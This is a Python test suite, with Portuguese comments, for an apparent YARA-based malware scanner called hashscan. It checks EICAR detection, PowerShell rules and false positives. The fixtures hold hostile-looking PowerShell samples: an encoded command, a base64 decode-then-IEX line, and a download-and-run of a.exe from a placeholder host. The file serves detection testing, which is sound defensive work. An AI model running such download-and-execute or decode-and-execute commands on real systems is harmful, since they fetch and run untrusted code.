import json

import pytest

from hashscan.cli import main
from hashscan.scanner import scan
from hashscan.yara_engine import RulesError, YaraEngine

# O EICAR é montado em tempo de execução, em pasta temporária, para que
# nenhum arquivo do repositório contenha a assinatura completa.
EICAR = (
    "X5O!P%@AP[4\\PZX54(P^)7CC)7}$"
    + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!"
    + "$H+H*"
).encode("ascii")


def write_eicar(path):
    try:
        path.write_bytes(EICAR)
        if path.read_bytes() != EICAR:
            raise OSError
    except OSError:
        pytest.skip("o antivírus da máquina bloqueou o arquivo EICAR")


@pytest.fixture(scope="module")
def engine():
    return YaraEngine()


@pytest.fixture(autouse=True)
def sem_base(monkeypatch, tmp_path):
    monkeypatch.setenv("HASHSCAN_DB", str(tmp_path / "nao-existe.db"))


def regras(findings):
    return {f["rule"] for f in findings}


def test_regras_embutidas_compilam(engine):
    nomes = {f"{r.namespace}.{r.identifier}" for r in engine.list_rules()}
    assert {"eicar.EICAR_Test_File", "powershell.PowerShell_Encoded_Command",
            "powershell.PowerShell_Decode_And_Execute",
            "download_execute.Script_Download_And_Execute"} <= nomes
    assert all(r.description for r in engine.list_rules())


def test_eicar_detectado(engine, tmp_path):
    f = tmp_path / "eicar.com"
    write_eicar(f)
    assert regras(engine.scan_file(f)) == {"eicar.EICAR_Test_File"}


def test_eicar_no_meio_de_arquivo_grande_nao_conta(engine, tmp_path):
    f = tmp_path / "grande.bin"
    f.write_bytes(b"A" * 500 + EICAR)
    assert "eicar.EICAR_Test_File" not in regras(engine.scan_file(f))


def test_powershell_codificado(engine, tmp_path):
    f = tmp_path / "x.bat"
    f.write_text("powershell.exe -NoProfile -enc " + "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA" * 2)
    assert "powershell.PowerShell_Encoded_Command" in regras(engine.scan_file(f))


def test_powershell_decodifica_e_executa(engine, tmp_path):
    f = tmp_path / "x.ps1"
    f.write_text("$c = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s))\nIEX $c\n")
    assert "powershell.PowerShell_Decode_And_Execute" in regras(engine.scan_file(f))


def test_download_e_executa(engine, tmp_path):
    f = tmp_path / "x.ps1"
    f.write_text("Invoke-WebRequest https://exemplo.invalid/a.exe -OutFile a.exe\nStart-Process a.exe\n")
    assert "download_execute.Script_Download_And_Execute" in regras(engine.scan_file(f))


@pytest.mark.parametrize("conteudo", [
    "Write-Host 'olá mundo'",
    "Invoke-WebRequest https://exemplo.invalid/dados.json -OutFile dados.json",  # só baixa
    "Start-Process notepad.exe",                                                 # só executa
    "Get-Process | Where-Object CPU -gt 100",
])
def test_scripts_comuns_nao_sao_marcados(engine, tmp_path, conteudo):
    f = tmp_path / "ok.ps1"
    f.write_text(conteudo)
    assert engine.scan_file(f) == []


def test_scan_integra_yara(engine, tmp_path):
    pasta = tmp_path / "p"
    pasta.mkdir()
    write_eicar(pasta / "eicar.com")
    (pasta / "ok.txt").write_text("nada aqui")
    report = scan(pasta, yara=engine)
    assert [f.path for f in report.flagged] == [str(pasta / "eicar.com")]


def test_regras_personalizadas_e_erro(tmp_path):
    ok = tmp_path / "ok"
    ok.mkdir()
    (ok / "minha.yar").write_text('rule Teste { strings: $a = "segredo" condition: $a }')
    eng = YaraEngine(ok)
    f = tmp_path / "f.txt"
    f.write_text("um segredo")
    assert regras(eng.scan_file(f)) == {"minha.Teste"}

    ruim = tmp_path / "ruim"
    ruim.mkdir()
    (ruim / "quebrada.yar").write_text("rule { condition: }")
    with pytest.raises(RulesError, match="quebrada.yar"):
        YaraEngine(ruim)

    with pytest.raises(RulesError):
        YaraEngine(tmp_path / "vazia-inexistente")


def test_cli_scan_com_yara(tmp_path, capsys):
    pasta = tmp_path / "p"
    pasta.mkdir()
    write_eicar(pasta / "eicar.com")
    out = tmp_path / "r.json"
    assert main(["scan", str(pasta), "--json", str(out)]) == 1
    data = json.loads(out.read_text(encoding="utf-8"))
    assert data["files"][0]["findings"][0]["rule"] == "eicar.EICAR_Test_File"
    assert "[!]" in capsys.readouterr().out

    assert main(["scan", str(pasta), "-q", "--no-yara"]) == 0


def test_cli_rules(capsys):
    assert main(["rules"]) == 0
    assert "EICAR_Test_File" in capsys.readouterr().out


def test_manifesto_de_modulo_powershell_nao_e_marcado(engine, tmp_path):
    """Falso positivo real: Microsoft.PowerShell.Utility.psd1 lista os comandos do módulo."""
    f = tmp_path / "Microsoft.PowerShell.Utility.psd1"
    f.write_text("""@{
GUID="1DA87E53-152B-403E-98DC-74D7B4D63D59"
ModuleVersion="7.0.0.0"
CmdletsToExport= "Format-List", "Invoke-Expression", "Invoke-WebRequest",
                 "Invoke-RestMethod", "Start-Sleep"
FunctionsToExport= @()
}""")
    assert engine.scan_file(f) == []


def test_script_que_baixa_e_executa_continua_marcado(engine, tmp_path):
    f = tmp_path / "x.ps1"
    f.write_text("# ModuleVersion citado num comentário não basta\\n"
                 "Invoke-WebRequest https://e.invalid/a.exe -OutFile a.exe\\nStart-Process a.exe")
    assert "download_execute.Script_Download_And_Execute" in {x["rule"] for x in engine.scan_file(f)}


def test_yara_pula_arquivo_grande_mas_hash_continua(tmp_path):
    """ISO/zip de vários GB estouravam o tempo do YARA; agora passam só pelo hash."""
    import hashlib
    from hashscan.db import HashDB
    pasta = tmp_path / "p"
    pasta.mkdir()
    grande = pasta / "grande.iso"
    grande.write_bytes(b"Invoke-WebRequest x -OutFile a.exe\nStart-Process a.exe\n" + b"\0" * 2048)
    with HashDB(tmp_path / "h.db") as db:
        db.add_many([hashlib.sha256(grande.read_bytes()).hexdigest()], "teste")
        rep = scan(pasta, hash_db=db, yara=YaraEngine(max_size=1024))
    f = rep.files[0]
    assert [x["type"] for x in f.findings] == ["hash"]  # YARA não rodou, hash sim
    assert rep.skipped == []
    assert YaraEngine(max_size=None).accepts(10**12)


def test_cli_yara_max_size(tmp_path):
    f = tmp_path / "x.ps1"
    f.write_text("Invoke-WebRequest https://e.invalid/a -OutFile a.exe\nStart-Process a.exe")
    assert main(["scan", str(f), "-q", "--yara-max-size", "10"]) == 0
    assert main(["scan", str(f), "-q", "--yara-max-size", "0"]) == 1
    assert main(["scan", str(f), "-q", "-j", "1", "--yara-max-size", "10"]) == 0
